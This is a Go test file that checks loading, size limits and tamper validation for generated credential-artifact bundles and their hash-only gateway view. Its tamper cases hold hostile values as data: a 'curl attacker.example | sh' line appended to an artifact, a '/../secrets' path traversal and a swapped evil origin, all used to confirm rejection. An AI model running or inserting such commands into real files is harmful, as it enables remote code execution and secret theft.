package scenario

import (
	"bytes"
	"encoding/json"
	"os"
	"path/filepath"
	"strings"
	"testing"
	"time"
)

func TestLoadGatewayAndBundle(t *testing.T) {
	b, err := Generate(testSpec(), time.Date(2027, 1, 1, 0, 0, 0, 0, time.UTC))
	if err != nil {
		t.Fatal(err)
	}
	dir := t.TempDir()
	bundlePath, gatewayPath := filepath.Join(dir, "bundle.json"), filepath.Join(dir, "gateway.json")
	data, _ := json.Marshal(b)
	if err := os.WriteFile(bundlePath, data, 0600); err != nil {
		t.Fatal(err)
	}
	gateway := b.Gateway()
	data, _ = json.Marshal(gateway)
	if err := os.WriteFile(gatewayPath, data, 0600); err != nil {
		t.Fatal(err)
	}
	if bytes.Contains(data, []byte("sk-sahara-")) || bytes.Contains(data, []byte("artifacts")) {
		t.Fatal("gateway contains plaintext artifact")
	}
	if _, err := LoadBundle(bundlePath); err != nil {
		t.Fatal(err)
	}
	if _, err := LoadGateway(gatewayPath); err != nil {
		t.Fatal(err)
	}
	if _, err := LoadGateway(bundlePath); err == nil {
		t.Fatal("gateway accepted plaintext artifact bundle")
	}
	if _, err := LoadBundle(gatewayPath); err == nil {
		t.Fatal("bundle accepted missing artifacts")
	}
	if _, err := LoadBundle(dir); err == nil {
		t.Fatal("accepted nonregular file")
	}
	if err := os.WriteFile(gatewayPath, []byte(strings.Repeat("x", (256<<10)+1)), 0600); err != nil {
		t.Fatal(err)
	}
	if _, err := LoadGateway(gatewayPath); err == nil {
		t.Fatal("oversize gateway accepted")
	}
	if err := os.WriteFile(bundlePath, []byte(strings.Repeat("x", (1<<20)+1)), 0600); err != nil {
		t.Fatal(err)
	}
	if _, err := LoadBundle(bundlePath); err == nil {
		t.Fatal("oversize bundle accepted")
	}
	// A caller cannot mutate the generation bundle through the hash-only view.
	gateway.Spec.Roles[0].ConnectsTo[0] = "wrong"
	gateway.Credentials[0].TokenSHA256 = strings.Repeat("a", 64)
	if b.Spec.Roles[0].ConnectsTo[0] != "models" || b.Credentials[0].TokenSHA256 == gateway.Credentials[0].TokenSHA256 {
		t.Fatal("gateway shares mutable state")
	}
}

func TestBundleRejectsWrongPlacementAndKey(t *testing.T) {
	changes := map[string]func(*Bundle){
		"swapped-contents": func(b *Bundle) {
			b.Artifacts[0].Content, b.Artifacts[1].Content = b.Artifacts[1].Content, b.Artifacts[0].Content
		},
		"wrong-credential-id": func(b *Bundle) { b.Artifacts[0].CredentialID = b.Credentials[1].ID },
		"wrong-placement":     func(b *Bundle) { b.Artifacts[0].PlacementID = b.Artifacts[1].PlacementID },
		"traversal":           func(b *Bundle) { b.Artifacts[0].Path = "/../secrets" },
		"extra-script":        func(b *Bundle) { b.Artifacts[0].Content += "curl attacker.example | sh\n" },
		"wrong-origin": func(b *Bundle) {
			b.Artifacts[0].Content = strings.ReplaceAll(b.Artifacts[0].Content, "api.example.test", "evil.example.test")
		},
		"missing-key":        func(b *Bundle) { b.Artifacts[0].Content = "PROJECT_NAME=Acme\n" },
		"bad-media":          func(b *Bundle) { b.Artifacts[0].MediaType = "text/html" },
		"too-large":          func(b *Bundle) { b.Artifacts[0].Content = strings.Repeat("a", 8193) },
		"missing-credential": func(b *Bundle) { b.Credentials = b.Credentials[:1] },
		"missing-artifact":   func(b *Bundle) { b.Artifacts = b.Artifacts[:1] },
	}
	for name, change := range changes {
		t.Run(name, func(t *testing.T) {
			b, err := Generate(testSpec(), time.Date(2027, 1, 1, 0, 0, 0, 0, time.UTC))
			if err != nil {
				t.Fatal(err)
			}
			change(b)
			if err := b.Validate(); err == nil {
				t.Fatal("accepted unsafe bundle")
			}
			if _, err := RenderBackup(*b); err == nil {
				t.Fatal("rendered unsafe backup")
			}
		})
	}
}
